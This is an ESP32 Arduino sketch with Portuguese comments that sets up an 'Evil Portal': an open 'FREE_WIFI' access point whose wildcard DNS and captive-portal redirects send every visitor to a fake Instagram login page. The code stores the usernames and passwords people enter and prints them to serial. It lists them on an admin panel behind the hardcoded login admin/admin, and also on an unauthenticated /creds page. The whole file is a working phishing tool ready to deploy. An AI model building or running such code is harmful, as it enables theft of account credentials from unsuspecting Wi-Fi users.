// SCRIPT CRIADO POR: APH0PH1S COM BASE NO EVIL PORTAL DO BRUCE
// FEITO DE BRASILEIRO PARA BRASILEIROS

#include <WiFi.h>
#include <DNSServer.h>
#include <WebServer.h>
#include <esp_wifi.h>

// Configurações do AP
const char* ssid = "FREE_WIFI";
const char* password = "";

// Credenciais admin
const char* adminUser = "Admin";
const char* adminPass = "admin";

// Servidores
DNSServer dnsServer;
WebServer server(80);

const byte DNS_PORT = 53;
IPAddress apIP(172, 0, 0, 1);
IPAddress netMsk(255, 255, 255, 0);

// Estrutura de credenciais
struct Credential {
  String username;
  String password;
  String timestamp;
};

Credential credentials[50];
int credentialCount = 0;

// Declarações
void handleRoot();
void handleLogin();
void handleCreds();
void handleAdminLogin();
void handleAdminAuth();
void handleAdminPanel();
void handleAdminClear();
String getAdminPanel();

void setup() {
  Serial.begin(115200);
  delay(1000);
  
  Serial.println("\n[*] Iniciando Evil Portal...");
  
  // Configura WiFi
  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(apIP, apIP, netMsk);
  WiFi.softAP(ssid, password);
  
  // Configurações avançadas para melhor compatibilidade
  esp_wifi_set_bandwidth(WIFI_IF_AP, WIFI_BW_HT20);
  esp_wifi_set_ps(WIFI_PS_NONE);
  
  Serial.print("[+] AP: ");
  Serial.println(ssid);
  Serial.print("[+] IP: ");
  Serial.println(WiFi.softAPIP());
  Serial.print("[+] Admin: http://");
  Serial.print(WiFi.softAPIP());
  Serial.println("/admin");
  Serial.print("[+] User: ");
  Serial.print(adminUser);
  Serial.print(" | Pass: ");
  Serial.println(adminPass);
  
  // DNS Server - captura TODOS os domínios
  dnsServer.start(DNS_PORT, "*", apIP);
  Serial.println("[+] DNS Server ativo");
  

  // Rotas admin primeiro ( a ordem importa)
  server.on("/admin", HTTP_GET, handleAdminLogin);
  server.on("/admin/auth", HTTP_GET, handleAdminAuth);
  server.on("/admin/panel", HTTP_GET, handleAdminPanel);
  server.on("/admin/clear", HTTP_GET, handleAdminClear);
  server.on("/creds", HTTP_GET, handleCreds);
  
  // Rota de login
  server.on("/login", HTTP_ANY, handleLogin);
  server.on("/post", HTTP_POST, handleLogin);
  server.on("/get", HTTP_GET, handleLogin);
  
  // Rotas de detecção de captive portal
  // Android
  server.on("/generate_204", HTTP_GET, []() {
    server.sendHeader("Location", "http://" + WiFi.softAPIP().toString(), true);
    server.send(302, "text/plain", "");
  });
  server.on("/gen_204", HTTP_GET, []() {
    server.sendHeader("Location", "http://" + WiFi.softAPIP().toString(), true);
    server.send(302, "text/plain", "");
  });
  
  // iOS/MacOS
  server.on("/hotspot-detect.html", HTTP_GET, []() {
    server.sendHeader("Location", "http://" + WiFi.softAPIP().toString(), true);
    server.send(302, "text/plain", "");
  });
  server.on("/library/test/success.html", HTTP_GET, []() {
    server.sendHeader("Location", "http://" + WiFi.softAPIP().toString(), true);
    server.send(302, "text/plain", "");
  });
  server.on("/hotspotdetect.html", HTTP_GET, []() {
    server.sendHeader("Location", "http://" + WiFi.softAPIP().toString(), true);
    server.send(302, "text/plain", "");
  });
  
  // Windows
  server.on("/ncsi.txt", HTTP_GET, []() {
    server.send(200, "text/plain", "Microsoft NCSI");
  });
  server.on("/connecttest.txt", HTTP_GET, []() {
    server.sendHeader("Location", "http://" + WiFi.softAPIP().toString(), true);
    server.send(302, "text/plain", "");
  });
  server.on("/redirect", HTTP_GET, []() {
    server.sendHeader("Location", "http://" + WiFi.softAPIP().toString(), true);
    server.send(302, "text/plain", "");
  });
  server.on("/success.txt", HTTP_GET, []() {
    server.send(200, "text/plain", "success");
  });
  
  // Firefox
  server.on("/canonical.html", HTTP_GET, []() {
    server.sendHeader("Location", "http://" + WiFi.softAPIP().toString(), true);
    server.send(302, "text/plain", "");
  });
  
  // Rota padrão
  server.on("/", HTTP_GET, handleRoot);
  server.onNotFound(handleRoot);
  
  server.begin();
  Serial.println("[+] Web Server ativo");
  Serial.println("[*] Evil Portal pronto!\n");
}

void loop() {
  dnsServer.processNextRequest();
  server.handleClient();
}

void handleRoot() {
  String html = F("<!DOCTYPE html><html><head><meta charset='UTF-8'>");
  html += F("<meta name='viewport' content='width=device-width,initial-scale=1,user-scalable=no'>");
  html += F("<meta http-equiv='Cache-Control' content='no-cache,no-store,must-revalidate'/>");
  html += F("<meta http-equiv='Pragma' content='no-cache'/>");
  html += F("<meta http-equiv='Expires' content='0'/>");
  html += F("<title>Instagram</title>");
  html += F("<style>");
  html += F("*{margin:0;padding:0;box-sizing:border-box}");
  html += F("body{background:#fafafa;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}");
  html += F(".container{background:#fff;border:1px solid #dbdbdb;border-radius:1px;max-width:350px;padding:40px;width:100%}");
  html += F(".logo{font-family:'Segoe Script',cursive;font-size:45px;text-align:center;margin-bottom:25px;background:linear-gradient(45deg,#f09433,#e6683c,#dc2743,#cc2366,#bc1888);-webkit-background-clip:text;-webkit-text-fill-color:transparent;font-weight:600}");
  html += F("input{background:#fafafa;border:1px solid #dbdbdb;border-radius:3px;font-size:14px;padding:9px 8px;width:100%;margin-bottom:6px}");
  html += F("input:focus{outline:none;border-color:#a8a8a8}");
  html += F("button{background:#0095f6;border:none;border-radius:8px;color:#fff;cursor:pointer;font-size:14px;font-weight:600;padding:7px 16px;width:100%;margin-top:8px}");
  html += F("button:active{opacity:0.7}");
  html += F(".divider{color:#8e8e8e;font-size:13px;font-weight:600;margin:18px 0;text-align:center;position:relative}");
  html += F(".divider:before,.divider:after{content:'';background:#dbdbdb;height:1px;position:absolute;top:50%;width:calc(50% - 50px)}");
  html += F(".divider:before{left:0}.divider:after{right:0}");
  html += F(".links{color:#00376b;font-size:12px;margin-top:12px;text-align:center}");
  html += F("a{color:#00376b;text-decoration:none}");
  html += F(".footer{color:#8e8e8e;font-size:11px;margin-top:20px;text-align:center}");
  html += F("</style></head><body>");
  html += F("<div class='container'>");
  html += F("<div class='logo'>Instagram</div>");
  html += F("<form method='POST' action='/post'>");
  html += F("<input type='text' name='username' placeholder='Telefone, usuário ou email' required autocomplete='username'/>");
  html += F("<input type='password' name='password' placeholder='Senha' required autocomplete='current-password'/>");
  html += F("<button type='submit'>Entrar</button>");
  html += F("</form>");
  html += F("<div class='divider'>OU</div>");
  html += F("<div class='links'><a href='#'>Esqueceu a senha?</a></div>");
  html += F("</div></body></html>");
  
  server.sendHeader("Cache-Control", "no-cache, no-store, must-revalidate");
  server.sendHeader("Pragma", "no-cache");
  server.sendHeader("Expires", "0");
  server.send(200, "text/html", html);
}

void handleLogin() {
  if(server.hasArg("username") && server.hasArg("password")) {
    String user = server.arg("username");
    String pass = server.arg("password");
    
    if(credentialCount < 50) {
      credentials[credentialCount].username = user;
      credentials[credentialCount].password = pass;
      credentials[credentialCount].timestamp = String(millis()/1000) + "s";
      credentialCount++;
    }
    
    Serial.println("\n========== CREDENCIAL CAPTURADA ==========");
    Serial.print("Usuario: ");
    Serial.println(user);
    Serial.print("Senha: ");
    Serial.println(pass);
    Serial.print("Total: ");
    Serial.println(credentialCount);
    Serial.println("==========================================\n");
    
    String html = F("<!DOCTYPE html><html><head><meta charset='UTF-8'>");
    html += F("<meta name='viewport' content='width=device-width,initial-scale=1'>");
    html += F("<title>Conectando...</title>");
    html += F("<style>body{background:#fafafa;font-family:-apple-system,BlinkMacSystemFont,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh}");
    html += F(".box{background:#fff;border:1px solid #dbdbdb;border-radius:1px;padding:40px;text-align:center;max-width:350px}");
    html += F("h1{color:#0095f6;font-size:22px;margin-bottom:10px}");
    html += F("p{color:#8e8e8e;font-size:14px}</style></head><body>");
    html += F("<div class='box'><h1> Verificando...</h1><p>Conectando à rede.</p></div>");
    html += F("</body></html>");
    
    server.send(200, "text/html", html);
  } else {
    handleRoot();
  }
}

void handleCreds() {
  String html = F("<!DOCTYPE html><html><head><meta charset='UTF-8'><title>Credenciais</title>");
  html += F("<style>body{font-family:monospace;background:#000;color:#0f0;padding:20px}");
  html += F("h2{border-bottom:2px solid #0f0;padding-bottom:10px}");
  html += F(".cred{background:#111;border-left:3px solid #0f0;margin:10px 0;padding:10px}</style></head><body>");
  html += F("<h2>CREDENCIAIS CAPTURADAS: ");
  html += String(credentialCount);
  html += F("</h2>");
  
  if(credentialCount == 0) {
    html += F("<p>Nenhuma credencial capturada ainda...</p>");
  } else {
    for(int i = credentialCount - 1; i >= 0; i--) {
      html += F("<div class='cred'>");
      html += "<b>User:</b> " + credentials[i].username + "<br>";
      html += "<b>Pass:</b> " + credentials[i].password + "<br>";
      html += "<b>Time:</b> " + credentials[i].timestamp;
      html += F("</div>");
    }
  }
  html += F("</body></html>");
  server.send(200, "text/html", html);
}

void handleAdminLogin() {
  String html = F("<!DOCTYPE html><html><head><meta charset='UTF-8'><title>Admin</title>");
  html += F("<style>body{align-items:center;background:#1a1a2e;color:#eee;display:flex;font-family:monospace;height:100vh;justify-content:center;margin:0}");
  html += F("main{background:#16213e;border-radius:8px;padding:2rem;width:320px;box-shadow:0 4px 20px rgba(0,0,0,.3)}");
  html += F("h2{color:#0f3;margin:0 0 1.5rem;text-align:center}");
  html += F("input{background:#0f1419;border:1px solid #0f3;border-radius:4px;color:#eee;font-family:monospace;font-size:1rem;margin-bottom:1rem;padding:.75rem;width:100%;box-sizing:border-box}");
  html += F("button{background:#0f3;border:none;border-radius:4px;color:#000;cursor:pointer;font-family:monospace;font-size:1rem;font-weight:bold;padding:.75rem;width:100%}</style>");
  html += F("<main><h2> PAINEL DO ADM </h2><form action='/admin/auth'>");
  html += F("<input name='u' placeholder='Username' required>");
  html += F("<input name='p' type='password' placeholder='Password' required>");
  html += F("<button type='submit'>LOGIN</button></form></main>");
  server.send(200, "text/html", html);
}

void handleAdminAuth() {
  if(server.hasArg("u") && server.hasArg("p")) {
    if(server.arg("u") == adminUser && server.arg("p") == adminPass) {
      server.sendHeader("Location", "/admin/panel");
      server.send(303);
    } else {
      server.send(401, "text/html", "<h1 style='text-align:center;font-family:monospace;color:#f33'>❌ Acesso Negado!</h1><div style='text-align:center'><a href='/admin'>Voltar</a></div>");
    }
  } else {
    server.sendHeader("Location", "/admin");
    server.send(303);
  }
}

void handleAdminPanel() {
  server.send(200, "text/html", getAdminPanel());
}

void handleAdminClear() {
  credentialCount = 0;
  Serial.println("[!] Dados limpos pelo admin");
  server.sendHeader("Location", "/admin/panel");
  server.send(303);
}

String getAdminPanel() {
  String html = F("<!DOCTYPE html><html><head><meta charset='UTF-8'><meta name='viewport' content='width=device-width,initial-scale=1'><title>Admin Panel</title>");
  html += F("<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#1a1a2e;color:#eee;font-family:monospace;padding:1rem}");
  html += F("header{background:#16213e;border-radius:8px;margin-bottom:1rem;padding:1.5rem;text-align:center}");
  html += F("h1{color:#0f3;font-size:1.5rem}h1 span{color:#0ff}");
  html += F(".stats{display:grid;gap:1rem;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));margin-bottom:1rem}");
  html += F(".stat-card{background:#16213e;border-left:4px solid #0f3;border-radius:4px;padding:1rem}");
  html += F("table{background:#16213e;border-radius:8px;margin-top:1rem;width:100%}");
  html += F("th{background:#0f3;color:#000;font-weight:bold;padding:1rem;text-align:left}");
  html += F("td{border-bottom:1px solid #0f1419;padding:1rem;word-break:break-all}");
  html += F("tr:hover{background:#0f1419}");
  html += F("button{border:none;border-radius:4px;cursor:pointer;font-family:monospace;margin-top:1rem;padding:.75rem 1.5rem}");
  html += F(".refresh{background:#0ff;color:#000}.clear{background:#f33;color:#fff}");
  html += F("@media(max-width:768px){table{font-size:.8rem}td,th{padding:.5rem}}</style>");
  html += F("<header><h1>🛡️ EVIL <span>PORTAL</span></h1></header>");
  html += F("<div class='stats'><div class='stat-card'><h3>📊 Capturados</h3><p style='font-size:2rem;color:#0f3;margin-top:.5rem'>");
  html += String(credentialCount);
  html += F("</p></div><div class='stat-card'><h3>💾 RAM Livre</h3><p style='font-size:2rem;color:#0ff;margin-top:.5rem'>");
  html += String(ESP.getFreeHeap() / 1024);
  html += F("KB</p></div></div>");
  
  if(credentialCount == 0) {
    html += F("<div style='background:#16213e;border-radius:8px;padding:2rem;text-align:center'><p style='color:#666'>⏳ Aguardando capturas...</p></div>");
  } else {
    html += F("<table><tr><th>#</th><th>👤 Usuário</th><th>🔑 Senha</th><th>⏰ Tempo</th></tr>");
    for(int i = credentialCount - 1; i >= 0; i--) {
      html += "<tr><td>" + String(credentialCount - i) + "</td>";
      html += "<td>" + credentials[i].username + "</td>";
      html += "<td>" + credentials[i].password + "</td>";
      html += "<td>" + credentials[i].timestamp + "</td></tr>";
    }
    html += F("</table>");
  }
  
  html += F("<button class='refresh' onclick='location.reload()'>🔄 ATUALIZAR</button> ");
  html += F("<button class='clear' onclick=\"if(confirm('Limpar?'))location.href='/admin/clear'\">🗑️ LIMPAR</button>");
  html += F("<script>setTimeout(()=>location.reload(),30000)</script></body></html>");
  
  return html;
}